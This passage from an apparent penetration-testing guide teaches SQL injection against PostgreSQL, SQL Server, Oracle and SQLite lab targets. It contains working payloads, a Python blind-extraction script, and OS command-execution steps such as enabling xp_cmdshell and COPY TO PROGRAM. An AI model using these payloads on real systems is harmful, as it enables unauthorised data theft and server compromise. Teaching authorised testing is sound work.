PostgreSQL is strongly typed, transactional for DDL as well as DML, and strict about casts. Most failed PostgreSQL payloads fail on typing, not on filtering. Lab target for this section: `http://pg-lab.local/orders?id=1`, PostgreSQL 15, database `pgshop`, application account `pgapp`.

### Fingerprinting PostgreSQL

- Error text such as `ERROR: unterminated quoted string at or near` or `org.postgresql.util.PSQLException` in a Java stack trace names the engine and often the driver.
- The cast operator is distinctive: `SELECT 1::int` parses only on PostgreSQL (and engines copying it).
- Dollar quoting is unique: `SELECT $$muse$$` returns the literal string without quote escaping.
- String concatenation uses `||`: `SELECT 'mu' || 'se'`.
- `VERSION()` returns a full banner such as `PostgreSQL 15.4 on x86_64-pc-linux-gnu, compiled by gcc (Debian 12.2.0-14) 12.2.0, 64-bit`. That banner leaks OS and compiler; quote it in evidence because it is exactly the kind of metadata a proof is meant to capture.

Fingerprint pair:

```sql
1 AND 1::int=1
1 AND 'mu'||'se'='muse'
```

Both must hold for the row to return. Either one failing while a generic boolean pair succeeds means the engine hypothesis is wrong or a cast happens in application code before the query.

### Error-based extraction in PostgreSQL

The workhorse is a forced cast failure. PostgreSQL includes the offending value in the error:

```sql
1 AND 1=CAST((SELECT VERSION()) AS int)
```

Error: `invalid input syntax for type integer: "PostgreSQL 15.4 on x86_64-pc-linux-gnu..."`. The full banner may exceed the field the application renders; extract a slice instead:

```sql
1 AND 1=CAST((SELECT SUBSTRING(VERSION(),1,20)) AS int)
```

Other reliable error oracles:

```sql
1 AND 1=CAST((SELECT current_database()) AS int)
1 AND 1=CAST((SELECT current_user) AS int)
1 AND 1=(SELECT 1/(CASE WHEN (SELECT current_user='pgapp') THEN 0 ELSE 1 END))
```

The division form gives a boolean error oracle: an error appears only when the condition is true, with no value leaked. That is useful when the application sanitizes error text but preserves the 500 status.

`QUERY` and division details to respect:

- PostgreSQL reports the first error and aborts the transaction. In an application using explicit transactions, one error can poison subsequent queries on the same connection until rollback; intermittent "sometimes the whole page breaks after my probe" behaviour is a known side effect, and it belongs in the report as an availability observation.
- `CAST` to `int` fails on strings containing non-numeric text. A purely numeric value (a port, a count) will cast cleanly and leak nothing; switch to a boolean division oracle for numeric targets.
- XML errors exist too: `xpath('/a/text()', '<a>' || VERSION() || '</a>')` style constructions are less reliable than cast errors on modern versions; prefer casts.

### UNION typing in PostgreSQL

UNION columns must be type-compatible, and PostgreSQL will not silently coerce a text marker into an integer column. Map types one position at a time:

```sql
-1 UNION SELECT NULL,NULL,NULL--
-1 UNION SELECT 'muse-marker-7f3a',NULL,NULL--
-1 UNION SELECT NULL,222,NULL--
-1 UNION SELECT NULL,NULL,333.5--
```

A `UNION types integer and character varying cannot be matched` error tells you the position is integer-typed: that error is progress, not failure. Replace the marker with a cast to force a value through a numeric position when the display field is numeric:

```sql
-1 UNION SELECT NULL, CAST((SELECT SUBSTRING(VERSION(),12,2)) AS int), NULL--
```

That renders `15`, the major version, because the slice is purely numeric. A slice such as `15.4` cannot cast to `int` in PostgreSQL — the cast raises an error instead of rendering, so non-numeric slices belong to the error channel, not the union channel. Choose the channel per position, and record which channel proved which fact.

Useful PostgreSQL specifics:

- `UNION` requires the same number of columns and compatible types in corresponding positions; there is no MySQL-style silent coercion to fall back on.
- String literals are typed as unknown and coerce freely; column references are typed strictly. A marker that works as a literal may fail when replaced by a column of a different type — add an explicit `::text` cast: `(SELECT table_name::text FROM information_schema.tables LIMIT 1)`.
- `LIMIT` and `OFFSET` inside the union branch let you walk rows one at a time when only the first row renders: `LIMIT 1 OFFSET 3`.

### PostgreSQL metadata map

```sql
SELECT datname FROM pg_database;
SELECT schemaname, tablename FROM pg_tables WHERE schemaname = 'public';
SELECT table_name, column_name, data_type FROM information_schema.columns WHERE table_name = 'orders';
SELECT current_user, session_user;
SELECT rolname, rolsuper, rolcreatedb, rolcreaterole FROM pg_roles WHERE rolname = current_user;
```

`pg_roles` is readable by all roles in modern PostgreSQL, but password hashes live in `pg_authid`, which is superuser-only. A proof stops at role attributes: `rolsuper = true` on an application account is a headline privilege finding by itself.

### PostgreSQL native exploitation paths

Recognition knowledge for code review and risk statements; execution needs separate authorization, exactly as with MySQL file paths.

`COPY ... TO` file write and `COPY ... FROM` file read require superuser or the `pg_read_server_files` / `pg_write_server_files` roles (PostgreSQL 11 and later):

```sql
COPY (SELECT 'muse-canary') TO '/tmp/canary.txt';
COPY orders TO '/tmp/orders.csv' WITH (FORMAT csv);
```

`COPY ... TO PROGRAM` executes a shell command as the operating-system user running PostgreSQL, superuser or `pg_execute_server_program` only:

```sql
COPY (SELECT 'x') TO PROGRAM 'id > /tmp/pg_id.txt';
```

Large-object functions `lo_import` and `lo_export` are the older file path and carry the same privilege requirements.

`dblink` and `postgres_fdw` let one PostgreSQL server query another. An injection that can create an extension or a foreign server has a lateral-movement story, but `CREATE EXTENSION` needs superuser for trusted-status reasons on most builds; check `pg_available_extensions` and the account's `rolsuper` flag before writing any of this into a report as more than theoretical.

Untrusted procedural languages are the classic escalation: if `plpython3u` or `plperlu` is already installed, a function body is operating-system code. Creating functions needs `CREATE` on a schema plus, for untrusted languages, superuser. The realistic audit question is narrow: does the application account have superuser, any of the three server-file roles, or `CREATE` in the public schema combined with an already-installed untrusted language? Record those three answers.

Application-side note: `psycopg` and JDBC both send one statement per `execute` by default in extended protocol mode, which is why stacked queries usually fail on PostgreSQL web stacks even when the injection is real. Simple-query protocol (used by some drivers and by `psql`) does allow multiple statements. Driver behaviour, not the database, is usually the deciding factor — name the driver in the report when stacking fails.

## Deep dive: Microsoft SQL Server

SQL Server differs from the other engines in three ways that dominate testing: batches (stacked statements are normal), the `sys` catalog, and a long history of powerful built-in procedures. Lab target: `http://mssql-lab.local/report?id=1`, SQL Server 2022, database `ReportDB`, application login `webapp`.

### Fingerprinting SQL Server

- Errors beginning `Microsoft OLE DB Driver for SQL Server`, `SqlException`, or `Unclosed quotation mark after the character string` name the stack.
- Bracket quoting works: `SELECT [name] FROM [products]`.
- Concatenation with `+`: `SELECT 'mu' + 'se'`.
- `@@VERSION` returns a banner beginning `Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64)`.
- `LEN()` exists and `LENGTH()` does not; `TOP 1` replaces `LIMIT 1`.

Fingerprint pair:

```sql
1 AND LEN('muse')=4
1 AND 'mu'+'se'='muse'
```

### Error-based extraction in SQL Server

The classic is a conversion error through `CONVERT` or through an implicit conversion in a comparison:

```sql
1 AND 1=CONVERT(int, @@VERSION)
```

Error 245 style text: `Conversion failed when converting the nvarchar value 'Microsoft SQL Server 2022 (RTM)...' to data type int.` The value is in the message.

```sql
1 AND 1=(SELECT TOP 1 name FROM sys.databases)
1 AND 1=CONVERT(int, (SELECT TOP 1 TABLE_NAME FROM INFORMATION_SCHEMA.TABLES))
```

`SELECT` without `TOP` inside a scalar context raises `Subquery returned more than 1 value` when more than one row exists — that error confirms a multi-row subquery executed, which is itself a usable boolean signal, but use `TOP 1 ... ORDER BY` forms for deterministic extraction.

Divide-by-zero boolean oracle:

```sql
1 AND 1=(SELECT CASE WHEN (SELECT DB_NAME())='ReportDB' THEN 1/0 ELSE 1 END)
```

Newer, quieter alternative: `JSON_VALUE` and XML `value()` errors on typed paths can echo values on SQL Server 2016 and later, but conversion errors remain the most portable across versions.

### UNION typing in SQL Server

SQL Server applies data-type precedence in UNION: `int` outranks `varchar`, so a string marker in an integer position is converted and usually fails with a conversion error naming the marker. That error is the mapping signal.

```sql
-1 UNION SELECT NULL,NULL,NULL--
-1 UNION SELECT 'muse-marker-7f3a',NULL,NULL--
-1 UNION SELECT NULL,222,NULL--
```

When the marker position errors with a conversion message containing `muse-marker-7f3a`, the position is numeric; when it renders, the position is character-typed. To display text through a numeric position, extract a numeric fact instead (for example `LEN(DB_NAME())`) or use the error channel for the text value.

SQL Server UNION specifics:

- No parentheses around the whole statement and no `LIMIT`; row limiting is `TOP` in the branch or `OFFSET/FETCH` with an `ORDER BY`.
- `@@VERSION`, `DB_NAME()`, `ORIGINAL_LOGIN()`, and `SYSTEM_USER` are the standard proof values.
- String aggregation for first-row-only pages: `STRING_AGG(table_name, ',')` within a subquery against `INFORMATION_SCHEMA.TABLES` (SQL Server 2017 and later).

### SQL Server metadata map

```sql
SELECT name FROM sys.databases;
SELECT name FROM sys.tables;
SELECT t.name AS table_name, c.name AS column_name, ty.name AS data_type
FROM sys.tables t
JOIN sys.columns c ON c.object_id = t.object_id
JOIN sys.types ty ON ty.user_type_id = c.user_type_id
WHERE t.name = 'Reports';
SELECT name, type_desc, is_disabled FROM sys.server_principals WHERE name = ORIGINAL_LOGIN();
SELECT permission_name FROM fn_my_permissions(NULL, 'SERVER');
SELECT permission_name FROM fn_my_permissions(NULL, 'DATABASE');
```

`fn_my_permissions` is the honest way to state privilege context: it returns what the current context can actually do, including effective permissions through group and role membership, which a raw role listing misses.

### SQL Server native exploitation paths

Recognition and audit knowledge; execution requires separate authorization.

`xp_cmdshell` runs an operating-system command as the SQL Server service account:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

Enabling it requires `sysadmin`. It is disabled by default since SQL Server 2005. The audit facts are: is the login in `sysadmin`, and is `xp_cmdshell` already enabled in `sys.configurations`? If both are false, the path is closed regardless of injection.

Linked servers are the lateral path:

```sql
SELECT name, provider, data_source FROM sys.servers;
EXEC sp_linkedservers;
```

A linked server configured with a privileged remote login turns a local injection into a query on another server, executed with the linked login's rights, via `OPENQUERY` or four-part names. Record linked servers in the blast-radius section whenever metadata reads are authorized; testers routinely miss them and understate impact.

Other paths to recognize in review:

- `OPENROWSET` with `SQLNCLI`/`MSOLEDBSQL` providers can reach other servers and, with `Ad Hoc Distributed Queries` enabled, files and external providers.
- OLE Automation procedures (`sp_OACreate` and friends) are legacy COM automation, disabled by default, `sysadmin`-gated.
- CLR assemblies marked `EXTERNAL_ACCESS` or `UNSAFE` are code execution by design; their presence is a configuration finding.
- Agent jobs (`msdb.dbo.sp_add_job`) are a persistence-shaped path available to `SQLAgentUserRole` and `sysadmin`; mention only as inferred impact, never create a job as a proof.

Batching note: the .NET `SqlClient` and most SQL Server drivers happily execute batches, so a stacked proof such as a conditional `WAITFOR` is realistic here in a way it is not on PostgreSQL. That same batching is why the authorization rule against destructive statements matters most on this engine: a stacked `DROP` would execute. Never send one.

## Deep dive: Oracle

Oracle is the engine where generic payloads fail most often for non-security reasons: the `dual` table requirement, `ROWNUM` semantics, date formats, and a catalog organized around owners. Lab target: `http://ora-lab.local/lookup?id=1`, Oracle 19c, schema `LABAPP`.

### Fingerprinting Oracle

- Error codes are numbered and distinctive: `ORA-01756: quoted string not properly terminated`, `ORA-00933: SQL command not properly ended`, `ORA-00907: missing right parenthesis`.
- A bare `SELECT` needs a source: `SELECT 1 FROM dual`.
- Concatenation is `||`; `NVL`, `DECODE`, and `ROWNUM` are idiomatic.
- The banner is reachable several ways: `SELECT banner FROM v$version WHERE ROWNUM = 1` (needs privilege on the view in some configurations), `SELECT version FROM product_component_version`, or `SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual`.

Fingerprint pair:

```sql
1 AND 1=(SELECT 1 FROM dual)
1 AND 'mu'||'se'='muse'
```

### Error-based extraction in Oracle

`UTL_INADDR.GET_HOST_NAME` error leak (older versions, still taught because it still appears on unpatched estates):

```sql
1 AND 1=UTL_INADDR.GET_HOST_NAME((SELECT banner FROM v$version WHERE ROWNUM=1))
```

An unknown-host error embeds the value. On patched systems the function raises a generic error; fall back to typed-function errors:

```sql
1 AND 1=CTXSYS.DRITHSX.SN(1, (SELECT banner FROM v$version WHERE ROWNUM=1))
1 AND 1=TO_NUMBER((SELECT SUBSTR(banner,1,20) FROM v$version WHERE ROWNUM=1))
```

`TO_NUMBER` on non-numeric text raises `ORA-01722: invalid number` without echoing the value in most configurations, so it works as a boolean error oracle (error vs no error), not a value leak. `CTXSYS.DRITHSX.SN` is version- and component-dependent (requires Oracle Text). Treat each Oracle error function as a hypothesis to test singly, and record the exact ORA code returned.

XML forms:

```sql
1 AND 1=XMLTYPE((SELECT banner FROM v$version WHERE ROWNUM=1))
```

Malformed XML errors can echo content on some versions. As with MySQL, one function per request, value sliced with `SUBSTR` to fit the message.

### UNION typing in Oracle

Oracle UNION is strictly typed and every branch must select from something, so a marker branch selects from `dual`:

```sql
-1 UNION SELECT NULL,NULL,NULL FROM dual--
-1 UNION SELECT 'muse-marker-7f3a',NULL,NULL FROM dual--
-1 UNION SELECT NULL,222,NULL FROM dual--
```

Type mismatch raises `ORA-01790: expression must have same datatype as corresponding expression`. Use typed NULLs to reduce noise once positions are known: `TO_CHAR(NULL)`, `TO_NUMBER(NULL)`, `TO_DATE(NULL)`.

Row limiting uses `ROWNUM` in a subquery or, from 12c, `FETCH FIRST 1 ROWS ONLY`:

```sql
-1 UNION SELECT banner,NULL,NULL FROM v$version WHERE ROWNUM=1--
```

Remember `ROWNUM` is assigned before `ORDER BY` in the same query block; "the first row" without an ordered subquery is arbitrary. For deterministic proofs, order inside a subquery and apply `ROWNUM` outside it.

### Oracle metadata map

```sql
SELECT * FROM global_name;
SELECT username FROM all_users;
SELECT owner, table_name FROM all_tables WHERE owner = 'LABAPP';
SELECT table_name, column_name, data_type FROM all_tab_columns WHERE table_name = 'CUSTOMERS';
SELECT grantee, privilege FROM dba_sys_privs WHERE grantee = 'LABAPP';
SELECT * FROM session_privs;
SELECT * FROM user_role_privs;
```

`session_privs` is the most honest privilege source: it lists what the current session can actually do, including privileges arriving through roles. `ALL_` views show what the account can see; `DBA_` views need `SELECT ANY DICTIONARY` or a DBA role, and an `ORA-00942` there is privilege evidence, not a failed test.

### Oracle native exploitation paths

Recognition knowledge; execution needs separate authorization.

- `UTL_HTTP.REQUEST` makes the database fetch a URL — the basis of Oracle HTTP out-of-band work. Since 11g, network access through `UTL_HTTP`, `UTL_SMTP`, `UTL_TCP`, and `UTL_INADDR` is controlled by ACLs in `DBA_NETWORK_ACLS`; an `ORA-24247: network access denied by access control list` error proves the function executed and the ACL blocked it, which is a complete OOB-mechanism proof with a blocked egress note.
- `UTL_FILE` reads and writes files in directory objects (`ALL_DIRECTORIES` lists them). `CREATE DIRECTORY` is administrative.
- Java in the database: `DBMS_JAVA` and Java stored procedures can run operating-system commands when the account holds `JAVAUSERPRIV` or specific `DBMS_JAVA` grants. Check `SELECT * FROM user_java_policy` / `DBA_JAVA_POLICY` during an authorized metadata read.
- `DBMS_SCHEDULER.CREATE_JOB` with `job_type => 'EXECUTABLE'` runs OS commands as the Oracle OS user; it requires the `CREATE JOB` privilege plus, for external jobs, additional configuration. Scheduler access on an application account is a privilege finding.
- `DBMS_LOB` plus external tables (`ORACLE_LOADER`) can read files the Oracle process can read, gated by directory objects.

Oracle stacked queries: PL/SQL blocks and `EXECUTE IMMEDIATE` inside stored procedures are where stacking lives; a plain JDBC/ODP.NET statement does not batch like SQL Server. Dynamic SQL inside a procedure (`EXECUTE IMMEDIATE v_sql`) is the single most common Oracle injection root cause in legacy estates, and it is invisible from the web tier — the call looks parameterized while the procedure body concatenates. Code review of procedure bodies is therefore part of Oracle scoping, not an optional extra.

## Deep dive: SQLite

SQLite is a library, not a server: no network listener, no user accounts, no grants. Impact is bounded by the host application's file access and by what else lives in the same database file. Lab target: an Android-backend sync API at `http://sqlite-lab.local/sync?id=1`, SQLite 3.39.

### Fingerprinting SQLite

- Errors such as `SQLite3::SQLException`, `unrecognized token`, or Python `sqlite3.OperationalError: unrecognized token: "'"` name the library.
- `sqlite_version()` returns a bare version such as `3.39.4`.
- Concatenation is `||`; there is no `dual`, no schemas beyond attached databases, and `PRAGMA` statements expose configuration.

```sql
1 AND 'mu'||'se'='muse'
-1 UNION SELECT sqlite_version(),NULL,NULL--
```

### Error-based and UNION behaviour in SQLite

SQLite has almost no value-leaking error functions. Error-based extraction in the MySQL sense largely does not exist; the realistic channels are UNION and boolean/timing inference. Type affinity is flexible like MySQL: a text marker in an integer column renders, because affinity converts rather than rejects in most cases.

Metadata lives in `sqlite_master` (alias `sqlite_schema`):

```sql
SELECT name, sql FROM sqlite_master WHERE type='table';
SELECT sql FROM sqlite_master WHERE name='notes';
```

The `sql` column stores the original `CREATE TABLE` text, including column names and types — the entire schema is one query away once a UNION channel exists. `PRAGMA table_info(notes)` is more precise but `PRAGMA` cannot be UNIONed or subqueried in most drivers, so `sqlite_master` is the practical metadata route through injection.

Attached databases matter: `PRAGMA database_list` cannot be injected through a SELECT context, but a stacked `ATTACH DATABASE` (see stacked queries below) changes what `sqlite_master` means. Through a pure SELECT channel, assume a single file.

### SQLite timing and heavy queries

There is no `SLEEP`. Timing oracles use expensive computation whose cost scales with a condition:

```sql
1 AND (CASE WHEN (SELECT SUBSTR(sqlite_version(),1,1)='3')
           THEN (WITH RECURSIVE a(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM a WHERE x < 500),
                                  b(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM b WHERE x < 500),
                                  c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x < 500)
                 SELECT COUNT(*) FROM a, b, c)
           ELSE 0 END) >= 0
```

Each recursive CTE generates 500 rows, so the cross join counts 500³ (125,000,000) combinations — seconds of CPU when the condition is true, while the false branch returns `0` immediately because `CASE` does not evaluate the unchosen branch. Calibrate the 500 like any other delay: start at 100 (1,000,000 combinations), measure against baseline jitter, and raise it only until the true-branch delay clears that jitter.

Cross-joining generated rows multiplies cost; `RANDOMBLOB` is the other standard primitive:

```sql
1 AND (CASE WHEN (1=1) THEN LENGTH(RANDOMBLOB(100000000)) ELSE 0 END) >= 0
```

`RANDOMBLOB(100000000)` allocates roughly 100 MB of pseudo-random data — measurable, and also a memory hazard on a phone-class backend. Start at 10 MB, measure, and increase only until the delay clears jitter. The discipline from the time-based section applies with extra force here because the cost is CPU and memory on the application host itself, not on a separate database tier.

### SQLite exploitation shape

- `load_extension()` loads shared libraries as SQL functions. It is disabled by default in most builds and drivers (Python's `sqlite3` requires `enable_load_extension`), and enabling it is an application decision. Its state cannot be probed through a plain SELECT channel reliably; treat it as a code-review item.
- Stacked `ATTACH DATABASE '/tmp/new.db' AS x; CREATE TABLE x.t (d TEXT);` followed by an `INSERT` is the classic SQLite file-write primitive when the driver allows multiple statements (Python `executescript` does; `execute` does not). Preconditions: stacked execution, a writable path, and later read-back or execution of the file by something else. List all three before claiming impact.
- Because there are no accounts, "privilege context" for SQLite means the OS permissions of the application process and the sensitivity of other tables in the same file. Say exactly that in the report instead of inventing a database-user concept.


## Blind inference optimization

Blind extraction is an information problem: every request should buy the maximum number of bits. The naive approach — `SUBSTRING(x, n, 1) = 'a'`, then `'b'`, then `'c'` — costs up to 26-plus requests per character on alphabetic data and collapses on real engagements where rate limits and request budgets are written into the scope record. The techniques below are the standard optimizations, with the arithmetic that justifies them.

### Binary search over character codes

Treat the character as a number and halve the range:

```sql
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 64
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 96
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 112
```

Seven comparisons pin down any printable ASCII character (range 32–126 is 95 values, and 2^7 = 128). Against the 26-request linear average for lowercase letters, binary search is roughly four times cheaper and, more importantly, has a fixed cost per character, which makes total request volume predictable before the run starts: characters × 7, plus one length discovery per string.

Engine spellings for the same primitive:

| Engine | Character code | Substring | Notes |
|---|---|---|---|
| MySQL | `ASCII()` / `ORD()` | `SUBSTRING(x,n,1)`, `MID`, `SUBSTR` | `ORD` differs from `ASCII` on multi-byte characters |
| PostgreSQL | `ASCII()` | `SUBSTRING(x FROM n FOR 1)` or `SUBSTR` | Also `UNICODE()` in newer versions for code points |
| SQL Server | `UNICODE()` / `ASCII()` | `SUBSTRING(x,n,1)` | `UNICODE` returns the UTF-16 code unit |
| Oracle | `ASCII()` | `SUBSTR(x,n,1)` | `DUMP` exists but is not needed for inference |
| SQLite | `UNICODE()` | `SUBSTR(x,n,1)` | No `ASCII()` function; `UNICODE` is the spelling |

Length discovery is also a search, not a scan:

```sql
1 AND LENGTH((SELECT DATABASE())) > 8
1 AND LENGTH((SELECT DATABASE())) > 4
1 AND LENGTH((SELECT DATABASE())) > 6
```

### Bit-wise extraction

Each character is eight independent yes/no questions, one per bit. With a bitwise AND the tester asks exactly eight questions per character and never wastes a question on range logic:

MySQL:

```sql
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 1) = 1
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 2) = 2
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 4) = 4
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 8) = 8
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 16) = 16
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 32) = 32
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 64) = 64
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 128) = 128
```

PostgreSQL spells the same idea with `GET_BIT` or with the `&` operator on integers after a cast; SQL Server uses `&` directly on the `UNICODE()` result; Oracle needs `BITAND(ASCII(...), n)`.

Why bit-wise matters in practice:

- Fixed cost: exactly 8 requests per character, parallelizable because the eight questions are independent — they can be sent concurrently when the scope record permits concurrency, cutting wall-clock time by the concurrency factor.
- Error tolerance: a single flipped answer corrupts one bit, and a re-ask of that one bit repairs it. A flipped answer inside a binary search corrupts the whole remaining search tree for that character.
- It composes with time-based channels: eight fixed delays per character are easier to budget than a variable search.

The counterweight: binary search averages fewer requests (about 6.6 for printable ASCII) when requests must be strictly serial and every answer is reliable. Choose per engagement: serial and stable oracle → binary search; parallel allowed or noisy oracle → bit-wise.

### Set-membership and dictionary shortcuts

Real values are rarely uniform random strings. Database names, table names, and usernames come from small vocabularies:

```sql
1 AND (SELECT DATABASE()) IN ('labshop','shop','store','app','prod','production')
1 AND (SELECT DATABASE()) LIKE 'lab%'
```

A handful of membership questions can replace a full character extraction when the goal is identification rather than transcription. For a proof, identification is usually the goal: proving the current database is `labshop` needs one true membership answer, not eight characters of extraction. Always ask whether the report needs the value or only needs a verified claim about the value.

Ordering comparisons on whole strings also shortcut: `>` on strings compares lexicographically in all five engines (collation caveats on MySQL and SQL Server, where default collations are case-insensitive — a `>` comparison there cannot distinguish case, which is why code-based search is the default for case-sensitive values).

### Oracle stability engineering

The optimization that matters most is not algorithmic; it is keeping the oracle truthful:

- Interleave a known-true and a known-false control every N requests (N = 20 is a workable default) and abort the run if a control flips. Session expiry, WAF escalation, and rate limiting all present first as control flips.
- Classify responses by a composite key — status, length bucket, and one body marker — not by length alone. Compression and dynamic page furniture move lengths by a few bytes between identical responses.
- Retry each question once on a transport error and mark the answer low-confidence; never let a timeout silently become a "false".
- Log question, answer, timestamp, and latency for every request. The log is both the audit trail for the scope record and the only way to re-verify an inferred character without re-running the extraction.
- Stop at proof depth. The standard proof needs a version prefix, a database name, or one test-record field — typically 10 to 30 characters, a few hundred requests at most. A run heading toward tens of thousands of requests has left proof territory and needs fresh authorization.

A minimal, rate-limited inference loop with controls, in Python, against the lab target:

```python
import requests, time, sys

BASE = "http://sqli-lab.local/product"
TRUE_MARKER = "Lab Widget"          # text present only when the row returns
session = requests.Session()

def ask(condition):
    # condition is a MySQL boolean expression over the injected id parameter
    r = session.get(BASE, params={"id": f"1 AND ({condition})"}, timeout=10)
    return TRUE_MARKER in r.text

def control_check():
    if not ask("1=1") or ask("1=2"):
        print("oracle unstable: control flipped, aborting", file=sys.stderr)
        sys.exit(1)

def extract(expr, max_len=32):
    # length by binary search
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if ask(f"LENGTH(({expr})) >= {mid}"):
            lo = mid
        else:
            hi = mid - 1
    length = lo
    out = []
    for pos in range(1, length + 1):
        code = 0
        for bit in (1, 2, 4, 8, 16, 32, 64):
            if ask(f"(ASCII(SUBSTRING(({expr}),{pos},1)) & {bit}) = {bit}"):
                code |= bit
            time.sleep(0.2)          # rate discipline: stay well under scope ceiling
        out.append(chr(code))
        if pos % 5 == 0:
            control_check()
    return "".join(out)

control_check()
print(extract("SELECT DATABASE()"))
```

The script embodies the rules: controls before and during the run, a hard length cap, a sleep between requests, and extraction limited to one metadata value.

## Time-based calibration and heavy-query techniques

A time-based proof is a measurement claim, and it stands or falls on calibration. This section is the measurement protocol in full; the summary discipline lives in the Techniques section above.

### Calibration protocol

1. Collect at least 20 baseline samples of the unmodified request at the same time of day and through the same network path as the test. Record each latency; do not average away the distribution.
2. Compute the median and the 95th percentile. On typical shared hosting the p95 sits at two to three times the median; on a quiet lab it sits within tens of milliseconds.
3. Choose a delay at least three times the baseline p95 spread above the median. If median is 120 ms and p95 is 300 ms, a 2-second delay is unambiguous; a 500 ms delay is not.
4. Send the delay payload with a false condition and confirm no delay: this proves the delay is conditional, not a property of the payload's size or shape.
5. Send true, false, baseline in rotation, five rounds minimum. Report the five medians per class, not the single best sample.
6. If any false or baseline sample crosses half the delay value, the channel is too noisy at that delay: raise the delay once, or abandon the timing channel and say so.

Native conditional delays per engine:

MySQL:

```sql
1 AND IF(ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 100, SLEEP(2), 0)
```

Note: `SLEEP` inside a query that returns many rows sleeps per row. Pin the row count with the surrounding context (a single-id lookup) or the delay multiplies and the "2 seconds" becomes 2 × rows. `BENCHMARK(5000000, SHA1('muse'))` is the older CPU-bound alternative; it heats the database CPU and its cost varies with server load, so `SLEEP` is preferred whenever available.

PostgreSQL:

```sql
1 AND 1=(SELECT CASE WHEN (SELECT current_user='pgapp')
                      THEN (SELECT 1 FROM pg_sleep(2)) ELSE 0 END)
```

`pg_sleep` returns void; wrapping it so the branch yields a comparable value keeps the outer query valid in contexts that require an integer. In a pure boolean context, `SELECT CASE WHEN cond THEN pg_sleep(2) END` as a subquery condition works through the `WHERE` of the outer query in many application shapes; test both forms singly.

SQL Server:

```sql
1; IF (SELECT DB_NAME())='ReportDB' WAITFOR DELAY '0:0:2'--
```

`WAITFOR` is a statement, so this needs batching. Where batching is unavailable, a heavy query is the fallback (below). Also note `WAITFOR DELAY '0:0:2'` inside a batch delays the whole batch response; drivers that return the first result set early can hide it — measure at the HTTP layer, end to end, which is what the application user experiences.

Oracle:

```sql
1 AND 1=(SELECT CASE WHEN (SELECT USER FROM dual)='LABAPP'
                     THEN DBMS_PIPE.RECEIVE_MESSAGE('muse',2) ELSE 0 END FROM dual)
```

`DBMS_PIPE.RECEIVE_MESSAGE` is a SQL-callable function: it waits up to the timeout in seconds for a message on the named pipe and returns a status code (`1` on timeout, which is why the true branch above compares equal to `1`). No sender ever writes to the `muse` pipe, so the true branch always waits the full 2 seconds and the false branch returns at once. Calling it requires `EXECUTE` on `DBMS_PIPE`, which is granted to `PUBLIC` by default, so most application accounts can use it. The fallback, where it is revoked, is a heavy analytic query.

SQLite: heavy computation only, as covered in the SQLite deep dive.

### Heavy-query techniques when no sleep exists

When the engine or the account offers no sleep primitive, generate cost conditionally:

- Cartesian self-join over a metadata table: `SELECT COUNT(*) FROM information_schema.columns a, information_schema.columns b, information_schema.columns c` costs the cube of the column count and exists on MySQL and PostgreSQL with the same shape.
- Repeated hashing: MySQL `BENCHMARK`, PostgreSQL `SELECT COUNT(*) FROM (SELECT MD5(i::text) FROM generate_series(1,500000) i) s`, SQL Server has no direct equivalent — use a recursive CTE or a cross join over `sys.all_columns`.
- Regular-expression backtracking on a crafted string is engine-dependent and load-variable; use it only when nothing else exists, and calibrate it like any other delay.

Heavy queries consume the shared resource the scope record exists to protect. Calibrate the smallest heavy query that clears jitter, run it the minimum number of times, and record CPU-side effects observed (error rates on sibling requests) in the evidence pack.

### Timing pitfalls that manufacture false findings

- Connection setup: the first request through a cold connection pool or a TLS handshake can cost more than a short delay. Warm the path with baseline requests before measuring.
- DNS and proxy variance on the tester side: measure through the same proxy the baseline used; a direct-vs-proxy mix invalidates the comparison.
- Server-side caching of the true branch: some stacks cache the rendered true response, making later true samples fast. Rotate a benign cache-buster and note it.
- Retries in HTTP clients: a client retrying a slow request doubles the observed latency and can turn a 2-second delay into a 4-second sample. Disable retries for timing runs and log attempt counts.
- Co-tenancy: another tenant's batch job is indistinguishable from your delay in a single sample. Rotation and repetition are the only defences; that is why the protocol demands rounds, not samples.

## Stacked queries by engine

A stacked query appends a whole second statement after a semicolon. Whether it executes is a property of the driver and API, not just the engine:

| Engine | Server accepts batches | Typical web driver behaviour | Realistic stacked channel |
|---|---|---|---|
| MySQL | Yes, when `CLIENT_MULTI_STATEMENTS` is set | mysqlnd/PDO default off; `mysqli_multi_query` on only if used | Rare through PDO; possible through older `mysql_query`-era code |
| PostgreSQL | Yes in simple protocol | `psycopg`/JDBC extended protocol: one statement; `pg_query` in PHP allows it | Possible in PHP stacks; rare in Python/Java stacks |
| SQL Server | Yes, batches are native | SqlClient, ODBC, JDBC all execute batches | Common; `WAITFOR` proofs rely on it |
| Oracle | No for plain statements; yes inside PL/SQL blocks | JDBC/ODP.NET single statement | Only via procedure internals or PL/SQL injection contexts |
| SQLite | Engine parses one at a time | Python `execute` one; `executescript` many; C API loops vary | Depends entirely on the host API call |

Testing protocol for stacking:

1. Prove it with a harmless conditional: a stacked delay (`; IF ... WAITFOR ...` on SQL Server, `; SELECT pg_sleep(2)` through a PHP PostgreSQL stack) changes timing only when the second statement runs.
2. A stacked error is the second choice: a deliberately invalid second statement that changes the response proves execution of the batch boundary.
